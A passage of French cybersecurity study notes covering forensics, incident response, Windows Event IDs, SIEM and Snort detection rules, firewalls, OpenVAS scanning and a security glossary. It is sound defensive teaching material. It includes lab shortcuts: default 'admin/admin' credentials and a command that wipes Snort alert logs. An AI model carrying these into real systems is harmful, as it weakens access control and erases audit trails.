**Définition :** appliquer une méthode scientifique pour collecter et analyser des preuves numériques, de façon **recevable** (utilisable en justice / en rapport).

**Méthodologie NIST (4 phases) :** **Collection → Examination → Analysis → Reporting.**
- **Collection** : acquérir les preuves.
- **Examination** : extraire et filtrer les données pertinentes.
- **Analysis** : reconstituer les faits (qui, quoi, quand, comment).
- **Reporting** : documenter de façon claire et reproductible.

**Chaîne de possession (chain of custody) :** traçabilité de chaque preuve (qui l'a manipulée, quand, comment). Si elle est rompue, la preuve n'est plus recevable. **Concept central de l'entretien forensics.**

**Ordre de volatilité (order of volatility) — capturer du plus volatile au moins volatile :**
- **Image mémoire (RAM)** : données **volatiles** (processus actifs, connexions réseau, clés de chiffrement). **À capturer EN PRIORITÉ, avant tout redémarrage** (un reboot efface la RAM).
- **Image disque** : données **non-volatiles** (fichiers, documents, historique web). Survit à l'extinction.

**Write blockers (bloqueurs d'écriture) :** matériel ou logiciel **indispensable** : ils permettent de lire le disque de la preuve **sans jamais y écrire**, pour préserver son intégrité (et donc sa recevabilité).

**Outils forensics à connaître :**

| Outil | Rôle |
|---|---|
| **FTK Imager** | Créer et lire des images disque (acquisition) |
| **Autopsy** | Plateforme d'analyse forensics disque (fichiers, timeline, artefacts) |
| **DumpIt** | Capturer une image mémoire (RAM) sous Windows |
| **Volatility** | Analyser une image mémoire (processus, connexions, injections) |
| **pdfinfo** | Extraire les métadonnées d'un PDF (auteur, date de création) |
| **exiftool** | Extraire les métadonnées d'une image (GPS, modèle d'appareil, date) |

**Commandes d'extraction de métadonnées (vues en lab) :**
```
pdfinfo ransom-letter.pdf     # auteur (ex. Ann Gree Shepherd) + date de création
exiftool photo.jpg            # coordonnées GPS + modèle d'appareil photo
```

- **Piège coordonnées GPS (rencontré) :** copier la syntaxe brute du terminal `51 deg 31' 4.00" N` dans Google/Bing Maps **échoue**. **Correction : remplacer `deg` par le symbole `°` et enlever les espaces superflus** → `51°31'04.0"N 0°05'48.3"W`, ce qui donne la vraie adresse (ex. *Milk Street*).

> **En entretien :** méthodo NIST (4 phases), chaîne de possession, ordre de volatilité (RAM avant disque), write blockers. Ces 4 mots-clés suffisent à montrer que tu maîtrises les fondamentaux.

#### Incident Response Fundamentals (réponse à incident)

**Définition :** la démarche organisée pour gérer un incident de sécurité de bout en bout, en limitant les dégâts et en apprenant pour la suite.

**Cycle SANS – PICERL (6 phases, le plus cité) :**
**P**reparation → **I**dentification → **C**ontainment → **E**radication → **R**ecovery → **L**essons Learned
(Préparation → Identification → Confinement → Éradication → Récupération → Leçons apprises).

**Cycle NIST (4 phases, la variante à connaître aussi) :** Preparation → Detection & Analysis → Containment, Eradication & Recovery → Post-Incident Activity.

**Playbook vs Runbook (distinction piège) :**
- **Playbook** : directives **stratégiques**, générales, par catégorie d'incident (le "quoi faire" de haut niveau).
- **Runbook** : instructions d'exécution **techniques**, étape par étape (le "comment faire" précis).

**Outils de la réponse à incident :** **SIEM** (corrélation et alerte), **AV** (antivirus, signatures), **EDR** (Endpoint Detection & Response : détection comportementale + réponse sur l'endpoint, plus avancé que l'AV).

**Analyse d'une attaque phishing (lab) :**
- **Vecteur** : pièce jointe malveillante (ex. envoyée par *Jeff Johnson*).
- **Portée (scope)** : ex. 3 machines ont **téléchargé** la pièce jointe, mais **1 seule l'a exécutée**.
- **Piège isolation (rencontré) :** confondre les hôtes qui ont **téléchargé** un fichier avec ceux qui l'ont **exécuté**. **Correction : confiner (Containment) la machine réellement infectée/active, mais garder une analyse systématique sur TOUTES les machines ciblées** (une pièce jointe téléchargée peut être exécutée plus tard).

> **En entretien :** connais PICERL dans l'ordre + savoir que NIST condense en 4 phases + la différence playbook/runbook + AV vs EDR. Ce sont des questions quasi garanties pour un poste blue team.

#### Logs Fundamentals (journaux)

**Définition :** un log est l'enregistrement horodaté d'un événement sur un système. C'est la **matière première** de toute détection et de tout forensics : sans logs, on est aveugle.

**Types de logs à citer :** logs système, logs applicatifs, logs de sécurité (authentification), logs réseau (firewall/proxy), logs web (Apache/Nginx).

**Windows – Event Viewer et les Event IDs (À CONNAÎTRE, questions récurrentes) :**

| Event ID | Signification |
|---|---|
| **4624** | Connexion **réussie** |
| **4625** | Échec d'authentification (connexion **ratée**) |
| **4634** | Déconnexion (logoff) |
| **4720** | **Création** d'un compte utilisateur |
| **4722** | Compte utilisateur **activé** |
| **4724** | Tentative de **réinitialisation** de mot de passe |
| **4725** | Compte utilisateur **désactivé** |
| **4726** | Compte utilisateur **supprimé** |
| **4688** | **Création d'un processus** (ex. exécution de `whoami`) |
| **104** | **Effacement** du journal d'événements (traces effacées par un attaquant) |

> **Moyen mnémo :** `46xx` = comptes et connexions ; `4624/4625` = le duo réussite/échec (les deux les plus demandés) ; `104` = un attaquant efface ses traces ; `4688` = un processus a été lancé.

**Linux / Apache – analyse en ligne de commande :**
```
cat access.log                              # lire brut un fichier de log
cat access1.log access2.log > combined.log  # fusionner plusieurs logs en un seul
grep "192.168.1.1" access.log               # filtrer les requêtes d'une IP précise
less access.log                             # navigation paginée : "/" pour chercher, "n" pour l'occurrence suivante
```
**Emplacements Linux des logs :** `/var/log/auth.log` ou `/var/log/secure` (authentification), `/var/log/httpd` ou `/var/log/apache` (web), `/var/log/cron` (tâches cron), `/var/log/kern` (noyau).

**Anatomie d'une ligne Apache (access log) :** `IP - - [date] "MÉTHODE chemin PROTOCOLE" code_HTTP taille "referer" "User-Agent"`. Le **User-Agent** trahit souvent l'outil (ex. `curl/7.68.0` = requête faite avec curl, pas un navigateur).

- **Piège téléchargement (rencontré) :** les navigateurs **bloquent** le téléchargement de fichiers `.log` contenant des IP/URL suspectes. **Correction : cliquer explicitement sur "Conserver le fichier" / "Keep".**

> **En entretien :** sache que 4624/4625 = succès/échec de connexion, 104 = effacement de logs, 4688 = exécution de processus. Et sache lire un access log Apache (repérer une IP, un code HTTP anormal, un User-Agent suspect).

---

### Solutions de sécurité : SIEM, pare-feu, IDS, scan de vulnérabilités (module 11)

> Les **outils** de la blue team. On passe des concepts (module 10) aux technologies concrètes qu'un analyste manipule tous les jours.

#### Intro to SIEM (Security Information and Event Management)

**Définition :** un SIEM collecte les logs de **toutes** les sources, les **normalise** dans un format unique, les **corrèle**, et détecte les activités malveillantes via des **règles de détection**. C'est le cerveau du SOC.

**Analogie :** une tour de contrôle qui reçoit les infos de tous les radars (endpoints, firewalls, serveurs), les met au même format, et fait sonner l'alarme quand un motif dangereux apparaît.

**Logs host-centric vs network-centric (question de tri classique) :**
- **Host-centric** (centré machine) : ce qui se passe **sur** un hôte → connexions Windows, exécution de processus, **activité du Registre**, fichiers.
- **Network-centric** (centré réseau) : ce qui **transite** → trafic **VPN**, connexions réseau, flux firewall/proxy.
- Exemples de lab : activité **Registre = host-centric** ; activité **VPN = network-centric**.

**Les 5 fonctionnalités clés d'un SIEM :**
1. **Collecte centralisée** des logs (agents/forwarders, plus besoin d'aller sur chaque machine).
2. **Normalisation** : *parsing* = découper un log en champs ; *normalisation* = tout mettre au même format (un log Windows et un log Linux deviennent comparables).
3. **Corrélation** : relier des événements isolés. Ex. VPN depuis une IP jamais vue + accès à un partage + exécution PowerShell + connexion sortante = possible **exfiltration** (compromission des identifiants VPN).
4. **Alerte temps réel** sur règles.
5. **Dashboards & reporting** (Splunk, ELK…).

**Règles de détection (comment ça marche) :** une règle est une expression logique. Exemples :
- 5 échecs de connexion en 10 s → alerte *Multiple Failed Login Attempts*.
- `EventID 104` → alerte *Event Log Cleared* (attaquant efface ses traces).
- `EventCode 4688` ET `NewProcessName` contient `whoami` → alerte *WHOAMI Execution Detected*.
> C'est **pour ça** que la normalisation est vitale : les règles surveillent des **paires champ-valeur**, impossible sans logs normalisés.

**Ingestion des logs (méthodes) :** **Agent/Forwarder** (Splunk), **Syslog**, **Manual Upload** (données offline), **Port-Forwarding**.

**Analyse d'alerte :** une fois l'alerte levée, on examine les événements liés, on vérifie la règle, puis on tranche **vrai positif** (→ investigation, isolation de l'hôte, blocage IP) ou **faux positif** (→ *tuning* de la règle pour éviter la répétition). C'est un **faux positif** qui nécessite généralement un ajustement (tuning) de la règle.
- **Lab crypto-minage (rencontré) :** alerte déclenchée par le processus `cudominer.exe`, lancé par l'utilisateur `chris` sur la machine `HR_02`, mot-clé de règle `miner` → **Vrai Positif**.

> **En entretien :** SIEM = collecte + normalisation + corrélation + alerte. Sache distinguer host-centric / network-centric et expliquer un scénario de corrélation.

#### Firewall Fundamentals (pare-feu)

**Définition :** un pare-feu inspecte le trafic **entrant et sortant** d'un appareil ou d'un réseau et l'autorise ou le bloque selon des **règles**.

**Analogie :** le vigile à l'entrée d'un bâtiment qui contrôle chaque personne entrant/sortant selon des consignes.

**Les 4 types (avec leur couche OSI — question quasi garantie) :**

| Type | Fonctionnement | Couche OSI |
|---|---|---|
| **Stateless** | Filtre paquet par paquet selon des règles fixes, **sans mémoire** des connexions précédentes. Rapide mais bête. | L3 / L4 |
| **Stateful** | Garde une **table d'état** des connexions : une connexion acceptée voit ses paquets suivants passer sans réinspection. | L3 / L4 |
| **Proxy** (application-level gateway) | Inspecte le **contenu** des paquets, masque les IP internes (anonymat), filtrage de contenu. | L7 |
| **NGFW** (Next-Gen) | Le plus avancé : **Deep Packet Inspection**, IPS intégré, analyse heuristique, déchiffrement **SSL/TLS**, threat intel. | L3 → L7 |

> Repères pour les questions : "garde l'état des connexions" = **stateful** ; "analyse heuristique" = **NGFW** ; "inspecte le trafic vers une application / contenu" = **proxy**.

**Composants d'une règle :** Source, Destination, **Port**, **Protocole**, **Action**, **Direction**.
**Actions :** **Allow** (autoriser), **Deny** (bloquer), **Forward** (rediriger vers un autre segment).
**Directions :** **Inbound** (entrant), **Outbound** (sortant), **Forward**.

**Windows Defender Firewall :** pare-feu intégré. Profils **Private** (réseau maison) et **Guest/Public** (réseau non fiable). Règles personnalisées via **Advanced Settings** → *Inbound/Outbound Rules* → *New Rule*.
- **Piège ports multiples (rencontré) :** séparer les ports par des **virgules SANS espace** → `80,443` (pas `80, 443`), sinon la règle échoue.

**Linux – Netfilter et ses utilitaires :** **Netfilter** est le framework noyau (filtrage, NAT, suivi de connexions). Utilitaires par-dessus :
- **iptables** : le plus répandu.
- **nftables** : le **successeur** d'iptables.
- **firewalld** : basé sur des zones prédéfinies.
- **ufw** (Uncomplicated Firewall) : le plus simple, pour débutants.

**Commandes ufw (à retenir) :**
```
sudo ufw status                 # état du pare-feu
sudo ufw enable / disable       # activer / désactiver
sudo ufw default allow outgoing # politique par défaut : autoriser le sortant
sudo ufw default deny outgoing  # politique par défaut : refuser tout le sortant
sudo ufw deny 22/tcp            # bloquer le SSH entrant (port 22 TCP)
sudo ufw status numbered        # lister les règles avec un numéro
sudo ufw delete 2               # supprimer la règle n°2
```

> **En entretien :** les 4 types de firewall et leur couche OSI, la différence **stateless vs stateful** (la plus demandée), et savoir que **nftables succède à iptables**.

#### IDS Fundamentals & Snort (détection d'intrusion)

**Définition :** un **IDS** (Intrusion Detection System) surveille le trafic **après** le pare-feu et **alerte** en cas d'activité suspecte. Il **détecte et notifie, il n'agit pas** (contrairement à un **IPS** qui bloque).

**Analogie :** le firewall est le vigile à l'entrée ; l'IDS est la **caméra de surveillance** à l'intérieur qui repère l'intrus qui a réussi à passer, et donne l'alerte.

**Modes de déploiement :**
- **HIDS** (Host-based) : installé **sur un hôte**, visibilité fine mais lourd à gérer à grande échelle.
- **NIDS** (Network-based) : surveille **tout le réseau**, vue centralisée.

**Modes de détection :**
- **Signature-based** : compare à une base de **signatures** (motifs d'attaques connues). Rapide, mais **aveugle aux zero-days**. (Snort en est un.)
- **Anomaly-based** : apprend un **comportement normal (baseline)** et alerte sur les écarts. Peut détecter des **zero-days**, mais beaucoup de **faux positifs**.
- **Hybrid** : combine les deux.

**Snort (l'IDS open-source de référence, 1998) — ses 3 modes :**

| Mode | Rôle |
|---|---|
| **Packet Sniffer** | Affiche le trafic brut (comme tcpdump), sans détection |
| **Packet Logging** | Enregistre le trafic dans un fichier **PCAP** (utile en forensics) |
| **NIDS** | Mode principal : détection temps réel selon les règles + alertes |

**Format d'une règle Snort :** `action protocole IP_src port_src -> IP_dst port_dst (options)`
Exemple : `alert icmp any any -> $HOME_NET any (msg:"Ping Detected"; sid:10001; rev:1;)`
- **action** : `alert` (alerter), `log`, `drop`…
- **protocole** : `icmp`, `tcp`, `udp`…
- **`$HOME_NET`** : variable = ton réseau (définie dans la config).
- **options / métadonnées** : `msg` (message affiché), `sid` (identifiant unique de la règle), `rev` (numéro de révision, incrémenté à chaque modif).

**Fichiers & commandes clés :**
```
/etc/snort                 # répertoire principal de Snort (config, règles)
/etc/snort/rules/local.rules   # fichier des règles PERSONNALISÉES
snort.lua                  # fichier de configuration (Snort 3), passé avec -c

# Détection temps réel sur l'interface loopback
sudo snort -q -l /var/log/snort -i lo -A alert_fast -c /etc/snort/snort.lua
# Analyse d'un fichier PCAP (forensics)
sudo snort -q -l /var/log/snort -r Task.pcap -A alert_fast -c /etc/snort/snort.lua
# Test d'un ruleset avec sortie console
sudo snort -c local.rules -r fichier.pcap -A console
```
- **`-c`** config, **`-r`** lire un pcap, **`-i`** interface, **`-l`** dossier de logs, **`-A`** mode d'alerte, **`-q`** silencieux.

**Snort Challenge (ce qu'on te demande vraiment) :** écrire des règles pour détecter du trafic précis (HTTP port 80, FTP port 21, fichiers PNG/GIF, torrents, MS17-010, Log4j), **compter les paquets détectés**, puis fouiller les logs (adresse dest d'un paquet, numéro ACK/SEQ, TTL, port source…). Méthode : écris la règle dans `local.rules`, lance Snort sur le pcap, lis le compte et le fichier de log. Pense à **vider les anciens logs et commenter les anciennes règles** entre deux exercices.

#### Snort en pratique : le mode d'emploi anti-galère (Snort Challenge)

> Cette sous-fiche est née d'une session entière de blocages sur le Snort Challenge. Chaque erreur ci-dessous m'a coûté du temps : elles sont toutes ici pour ne plus jamais repasser par là. À lire AVANT de lancer Snort sur un pcap.

**0. Snort 2 vs Snort 3 : ne pas mélanger les syntaxes.** C'est le piège n°1.
- La room **IDS Fundamentals** tourne en **Snort 3** : config = `snort.lua`, alerte = `-A alert_fast`.
- La room **Snort Challenge** tourne en **Snort 2** (2.9.7) : config = **ton fichier de règles directement** (`-c local.rules`), alerte = `-A console` ou `-A full`.
- Erreur vécue : `ERROR: Unknown command line alert option: alert_fast` → j'utilisais la syntaxe Snort 3 dans un environnement Snort 2. Solution : `-A console` (affiche à l'écran) ou `-A full` (écrit dans le fichier).

**1. Se placer dans le BON dossier, éditer le BON fichier.** `-c local.rules` sans chemin = "le `local.rules` du dossier où je suis". Deux erreurs vécues :
- lancé depuis `~` → `Unable to open rules file "local.rules"` (pas au bon endroit). Réflexe : `cd` dans le dossier de la tâche d'abord, `ls` pour voir `local.rules` **et** le `.pcap` côte à côte. L'invite (`~$` vs `.../TASK-2 (HTTP)$`) te dit toujours où tu es.
- édité `/etc/snort/rules/local.rules` alors que Snort lisait celui du dossier de la tâche → mes modifs ne servaient à rien. **Le fichier que tu édites et celui que Snort lit doivent être le MÊME.**
- dossier avec espace/parenthèses : `cd "TASK-2 (HTTP)"` (guillemets) ou la touche Tab.

**2. Toute ligne non-règle DOIT commencer par `#`.** Erreur vécue : la 1re ligne `$Id: local.rules,v ...` avait perdu son `#` → Snort affiche **`0 Snort rules read`** (aucune règle chargée, donc 0 alerte) sans planter franchement. Vérifie au démarrage la ligne **`X Snort rules read`** : si c'est `0`, une ligne parasite casse le fichier.

**3. `->` vs `<>` : le sens de la règle.**
- `->` = **un seul sens** (gauche = source, droite = destination). `any any -> any 80` ne capture que client→serveur, tu rates la moitié.
- `<>` = **bidirectionnel** (un côté OU l'autre). `any any <> any 80` capture aller **et** retour. C'est ça qui donne le bon total.
- Snort n'a **pas** de `<-` : pour l'autre sens, inverse les deux côtés toi-même.
- Piège vécu : `any 80 -> any 80` = condition quasi impossible (les deux ports à 80) → ~0 paquet.

**4. Lire le NOMBRE de paquets détectés.** Le compte est dans le **résumé de fin** (`Action Stats → Alerts: N`). Piège vécu : `-q` (quiet) **masque ce résumé** → écran vide alors que tout marche. Pour compter : lance **sans `-q`** et lis `Alerts: N`.

**5. Vider le log AVANT chaque run.** Snort **ajoute** au fichier `alert`, il ne l'écrase pas. Si tu ne vides pas, les résultats s'empilent et faussent tout. Réflexe entre deux exercices :
```
sudo rm -f /var/log/snort/alert /var/log/snort/snort.log.*
```

**6. Lire UN paquet précis proprement (la meilleure méthode).** Lis le **pcap brut** (pas le log, qui peut dupliquer les trames), avec l'option `-n` (= "ne lire que les n premiers paquets") + `tail` :
```
sudo snort -q -r LE.pcap -n 63 -v | tail -n 5
```
`-n 63` s'arrête au paquet 63, `tail` n'affiche que le dernier bloc = pile le paquet 63. Change juste le numéro. `-d` en plus (`-dv`) affiche la **charge utile** (utile pour lire une bannière FTP, un `220`, etc.).

> Piège vécu : lire le fichier `alert` avec `sed -n '63p'` donne la **ligne** 63, pas le **paquet** 63 (un paquet = plusieurs lignes) ; et ce log ne contient que les paquets filtrés par la règle, donc sa numérotation ne correspond pas à celle de la room. La méthode `-n N | tail` lit le vrai pcap dans le bon ordre. `sed` = par ligne ; `awk -v RS= 'NR==N'` = par bloc.

**7. La carte d'un bloc de paquet (toujours la même structure) :**
```
05/13-10:17:10.205385 65.208.228.223:80 -> 145.254.160.237:3372   <- ligne 1 : source -> destination (IP:port)
TCP TTL:47 TOS:0x0 ID:49316 IpLen:20 DgmLen:1420 DF               <- ligne 2 : TTL, ID, taille
***A**** Seq: 0x114C7C80  Ack: 0x38AFFFF3  Win: 0x1920  TcpLen:20  <- ligne 3 : flags, Seq, Ack
```
| Tu cherches | Où | 
|---|---|
| IP/port **source** | ligne 1, avant `->` |
| IP/port **destination** | ligne 1, après `->` |
| **TTL** | ligne 2, après `TTL:` |
| **SEQ / ACK** | ligne 3, après `Seq:` / `Ack:` |

> Note : SEQ et ACK peuvent être demandés **en hexa** (ex. `0x38AFFFF3`), la room les accepte tels quels, pas besoin de convertir. Si elle veut du décimal : `printf "%d\n" 0x38AFFFF3`.

**8. Règles à contenu (`content:`) pour le FTP.** On détecte les **codes de réponse du serveur** (qui partent du port 21) :

| But | Code | Règle |
|---|---|---|
| Tout le trafic FTP | — | `alert tcp any any <> any 21 (msg:"FTP"; sid:1000001; rev:1;)` |
| Échec de login | `530` | `alert tcp any 21 -> any any (msg:"FTP Fail"; content:"530"; sid:1000002; rev:1;)` |
| Login réussi | `230` | `alert tcp any 21 -> any any (msg:"FTP OK"; content:"230"; sid:1000003; rev:1;)` |
| User OK, mot de passe attendu | `331` | `alert tcp any 21 -> any any (msg:"FTP 331"; content:"331"; sid:1000004; rev:1;)` |
| Idem pour un user précis | `331`+nom | `alert tcp any 21 -> any any (msg:"FTP admin"; content:"331"; content:"Administrator"; sid:1000005; rev:1;)` |

- `content:"..."` = Snort inspecte **l'intérieur** du paquet et alerte si le texte y est. Deux `content:` = condition **ET** (les deux doivent être présents).
- Le **nom du service FTP** se lit dans la bannière (code `220`) avec `-dv`. Format type "Microsoft FTP Service" (3 mots).

**9. Format de sid.** Utilise un **sid ≥ 1000000** (les numéros en dessous sont réservés). Un `rev:1;` suffit pour une règle neuve.

> **En entretien :** IDS vs IPS (détecte/alerte vs bloque), HIDS vs NIDS, signature vs anomaly (et pourquoi seul l'anomaly attrape les zero-days), et les 3 modes de Snort.

#### Vulnerability Scanning (scan de vulnérabilités)

**Définitions :** une **vulnérabilité** est une faiblesse (logicielle/matérielle) exploitable ; la corriger s'appelle **patching** (le correctif = un **patch**). Le **scan de vulnérabilités** inspecte automatiquement des systèmes pour trouver ces faiblesses et produit un rapport.

**Types de scans (2 axes, questions classiques) :**
- **Authenticated vs Unauthenticated :** *authenticated* = on fournit les **identifiants** de la cible → vue profonde (config, applis installées), simule un attaquant ayant déjà un accès. *Unauthenticated* = **sans identifiants**, juste l'IP → vue externe.
- **Internal vs External :** depuis **l'intérieur** du réseau vs depuis **l'extérieur**. En pratique : authenticated ↔ interne, unauthenticated ↔ externe.

**Outils du marché :**

| Outil | Éditeur / notes |
|---|---|
| **Nessus** | Tenable. Open-source à l'origine (1998), **désormais propriétaire** (racheté 2005). On-premise. |
| **Qualys** | Cloud (SaaS), continu + compliance + gestion d'actifs. |
| **Nexpose** | **Rapid7**. Scores de risque selon la valeur de l'actif. On-premise/hybride. |
| **OpenVAS** | **Greenbone Security**, **open-source**. Le scanner libre de référence. |

**CVE & CVSS (le duo à ne pas confondre) :**
- **CVE** (Common Vulnerabilities and Exposures) : l'**identifiant unique** d'une vulnérabilité, géré par la **MITRE Corporation**. Format : `CVE-ANNÉE-NUMÉRO` (ex. `CVE-2024-9374`).
- **CVSS** (Common Vulnerability Scoring System) : le **score de sévérité** de 0 à 10.

| Score CVSS | Sévérité |
|---|---|
| 0.0 – 3.9 | Low |
| 4.0 – 6.9 | Medium |
| 7.0 – 8.9 | High |
| 9.0 – 10 | Critical |
> Ex. un score de **5.3 = Medium**.

**OpenVAS (lab) :** installé via **Docker**, interface web sur `https://127.0.0.1`. Workflow : *Scans → Tasks → New Task* (nom + cible IP) → lancer (play) → attendre "Done" → cliquer le nombre de vulns pour le détail → exporter un rapport.
```
sudo apt install docker.io                                   # installer Docker
sudo docker run -d -p 443:443 --name openvas immauss/openvas # lancer OpenVAS (1re fois)
docker start openvas                                         # redémarrer le conteneur
```
Identifiants par défaut du lab : `admin` / `admin`.

> **En entretien :** CVE (identifiant, MITRE) vs CVSS (score, 0-10), authenticated vs unauthenticated, et citer Nessus/Qualys/Nexpose/OpenVAS avec leurs éditeurs.

---

## 4. Glossaire (concepts & définitions)

> Mes définitions, avec mes mots.

- **Sécurité offensive (offensive security)** : simuler les attaques d'un vrai pirate pour trouver les failles AVANT lui. "Pour déjouer un hacker, il faut penser comme lui."
- **Sécurité défensive (defensive security)** : protéger les systèmes contre les attaques. Deux volets : la **prévention** (durcir et protéger AVANT l'attaque) et la **réaction** (surveiller le réseau, neutraliser la menace en cours, puis identifier l'attaquant et sa méthode). C'est le rôle de la blue team.
- **Red team (équipe offensive)** : ceux qui attaquent, avec autorisation, pour trouver les failles.
- **Blue team (équipe défensive)** : ceux qui protègent, surveillent, détectent et répondent aux attaques.
- **SOC (Security Operations Center)** : l'équipe/centre qui surveille en continu le système pour détecter les attaques.
- **Réponse à incident (incident response)** : les actions pour stopper et gérer une attaque en cours.
- **Forensics (investigation numérique)** : analyser après coup pour comprendre ce qui s'est passé et qui a attaqué.
- **DFIR** : Digital Forensics & Incident Response, le domaine qui combine enquête forensics et réponse à incident.
- **Threat Intelligence** : renseignement sur les menaces (qui attaque, avec quels outils, quelles cibles) pour anticiper.
- **IOC (Indicator of Compromise)** : une trace qui signale une compromission (IP malveillante, hash de malware, domaine C2).
- **SIEM (Security Information and Event Management)** : outil qui centralise, normalise et corrèle les logs pour détecter et alerter. Le cerveau du SOC.
- **Parsing / Normalisation** : *parsing* = découper un log en champs ; *normalisation* = mettre tous les logs au même format.
- **Corrélation** : relier des événements isolés pour révéler une attaque (ex. VPN inhabituel + PowerShell + connexion sortante = exfiltration).
- **Host-centric vs network-centric** : logs centrés sur une machine (Registre, processus, connexions Windows) vs centrés sur le réseau (VPN, flux firewall).
- **Vrai positif / faux positif** : alerte sur une activité réellement malveillante vs alerte sur une activité bénigne (un faux positif demande un *tuning* de la règle).
- **Les 5 W (alert triage)** : What, When, Where, Who, Why. La grille de tri d'une alerte au SOC.
- **Analystes L1/L2/L3** : L1 = tri des alertes, L2 = investigation, L3 = threat hunting / forensics avancé.
- **Event ID** : identifiant numérique d'un événement Windows (4624 connexion OK, 4625 échec, 4720 création compte, 104 logs effacés, 4688 processus lancé).
- **Chaîne de possession (chain of custody)** : traçabilité de chaque preuve numérique ; si rompue, la preuve n'est plus recevable.
- **Ordre de volatilité (order of volatility)** : capturer du plus volatile (RAM) au moins volatile (disque). La RAM se capture avant tout redémarrage.
- **Write blocker (bloqueur d'écriture)** : matériel/logiciel qui lit un disque preuve sans jamais y écrire, pour préserver son intégrité.
- **PICERL** : les 6 phases SANS de réponse à incident : Preparation, Identification, Containment, Eradication, Recovery, Lessons Learned.
- **Playbook vs Runbook** : playbook = directives stratégiques par type d'incident ; runbook = instructions techniques étape par étape.
- **AV vs EDR** : antivirus (détection par signatures) vs Endpoint Detection & Response (détection comportementale + réponse sur l'endpoint, plus avancé).
- **Firewall (pare-feu)** : filtre le trafic entrant/sortant selon des règles. Types : stateless (L3/L4), stateful (L3/L4, garde l'état), proxy (L7), NGFW (L3-L7, DPI + IPS).
- **Netfilter** : framework de pare-feu du noyau Linux ; outils par-dessus : iptables, nftables (son successeur), firewalld, ufw (le plus simple).
- **IDS / IPS** : Intrusion Detection System (détecte et alerte) vs Intrusion Prevention System (détecte ET bloque).
- **HIDS / NIDS** : IDS installé sur un hôte vs IDS qui surveille tout le réseau.
- **Signature-based vs anomaly-based** : détection par motifs connus (aveugle aux zero-days) vs détection d'écart au comportement normal (attrape les zero-days, plus de faux positifs).
- **Snort** : IDS/IPS open-source de référence. 3 modes : packet sniffer, packet logging (PCAP), NIDS. Règles dans `local.rules` (`sid`, `rev`, `msg`).
- **Patching / patch** : corriger une vulnérabilité (patch = le correctif appliqué).
- **CVE (Common Vulnerabilities and Exposures)** : identifiant unique d'une vulnérabilité (géré par MITRE), format `CVE-année-numéro`.
- **CVSS (Common Vulnerability Scoring System)** : score de sévérité de 0 à 10 (0-3.9 low, 4-6.9 medium, 7-8.9 high, 9-10 critical).
- **Scan authentifié vs non authentifié** : avec les identifiants de la cible (vue profonde, interne) vs sans (vue externe, juste l'IP).
- **Scanners de vulnérabilités** : Nessus (Tenable, propriétaire), Qualys (cloud), Nexpose (Rapid7), OpenVAS (Greenbone, open-source).
- **Test d'intrusion / pentest** : mission autorisée où on attaque un système pour évaluer sa sécurité, dans un cadre légal.
- **Ethical hacking (hacking éthique)** : utiliser les techniques de hacking légalement et avec autorisation.
- **Vulnérabilité** : une faiblesse d'un système qu'un attaquant peut exploiter.
- **Brute-force** : tout essayer automatiquement jusqu'à trouver (ici des noms de pages, ailleurs des mots de passe).
- **Énumération de répertoires (directory busting)** : utiliser une wordlist pour découvrir les pages/dossiers cachés d'un site.
- **Wordlist (dictionnaire)** : un fichier texte contenant une longue liste de mots/noms à tester.
- **Flag (drapeau)** : une chaîne de caractères secrète à trouver, qui prouve qu'on a réussi le challenge.
- **Processus (process)** : un programme en cours d'exécution. Chaque processus a un numéro unique, le **PID**.
- **PID (Process ID)** : le numéro d'identification unique d'un processus.
- **Démon / service (daemon)** : un programme qui tourne en arrière-plan en permanence (ex : le service SSH).
- **Namespace (espace de noms)** : mécanisme d'isolation des processus, base des conteneurs (Docker). Chaque namespace "croit" être seul sur la machine.
- **SSH (Secure Shell)** : protocole pour se connecter et administrer une machine à distance, de façon chiffrée.
- **root** : le super-utilisateur, l'administrateur tout-puissant d'un système Linux. Le Graal du pentester.
- **Élévation de privilèges (privesc)** : passer d'un accès limité à un accès administrateur (root).
- **Permissions (droits)** : qui peut lire (r), écrire (w), exécuter (x) un fichier.
- **SUID** : permission spéciale qui fait qu'un fichier s'exécute avec les droits de son propriétaire (souvent root). Piste classique de privesc.
- **cron / tâche planifiée** : mécanisme qui exécute des commandes automatiquement à intervalle régulier.
- **UAC (User Account Control)** : mécanisme Windows qui exige une autorisation admin avant qu'un programme modifie le système. Icône bouclier = élévation requise.
- **NTFS** : le système de fichiers de Windows, qui gère les permissions et le chiffrement.
- **Registre (Registry)** : la base de données centrale de la configuration de Windows (éditée avec `regedit`).
- **RDP (Remote Desktop Protocol)** : protocole pour se connecter au bureau d'une machine Windows à distance (port 3389). Le cousin Windows du SSH.
- **Active Directory (AD)** : annuaire central qui gère utilisateurs, machines et droits dans un réseau Windows d'entreprise.
- **Contrôleur de domaine (DC)** : le serveur qui héberge l'AD et authentifie le domaine. Cible n°1 d'un pentest interne.
- **Domaine (Domain)** : regroupement logique de machines et de comptes gérés ensemble (ex : THM).
- **OU (Organizational Unit)** : conteneur pour organiser les objets d'un domaine.
- **GPO (Group Policy Object)** : règles appliquées automatiquement aux objets d'un domaine.
- **Mouvement latéral (lateral movement)** : se déplacer d'une machine compromise à une autre dans un réseau.
- **Kerberos** : le protocole d'authentification par tickets d'un domaine AD (utilisé par défaut).
- **KDC (Key Distribution Center)** : le service du DC qui distribue les tickets Kerberos.
- **TGT (Ticket Granting Ticket)** : le ticket maître remis à la connexion, qui prouve qu'on est authentifié.
- **TGS (Ticket Granting Service / Service Ticket)** : le ticket qui donne accès à un service précis, obtenu en présentant son TGT.
- **NTLM** : ancien protocole d'authentification Windows (basé sur le hash du mot de passe), moins sûr que Kerberos.
- **Forêt (Forest)** : le plus haut niveau d'organisation AD, un regroupement d'arbres de domaines.
- **Trust (relation d'approbation)** : lien qui permet à un domaine d'accéder aux ressources d'un autre.
- **Port** : numéro qui identifie un service sur une machine (ex : 80 = web, 22 = SSH). 65535 possibles.
- **TCP** : protocole de transport fiable, avec connexion, qui garantit la livraison.
- **UDP** : protocole de transport rapide, sans connexion ni garantie.
- **Modèle OSI** : découpage d'une communication réseau en 7 couches (du physique à l'application).
- **Adresse IP** : adresse logique d'une machine sur un réseau. **Adresse MAC** : identifiant physique de la carte réseau.
- **DNS (Domain Name System)** : traduit un nom de domaine (google.com) en adresse IP.
- **DHCP** : attribue automatiquement une adresse IP à une machine qui rejoint le réseau.
- **ARP** : associe une adresse IP à une adresse MAC sur le réseau local.
- **NAT** : partage d'une seule IP publique par plusieurs machines d'un réseau privé.
- **TLS/SSL** : protocole qui chiffre les communications (le "S" de HTTPS), assure confidentialité et authenticité.
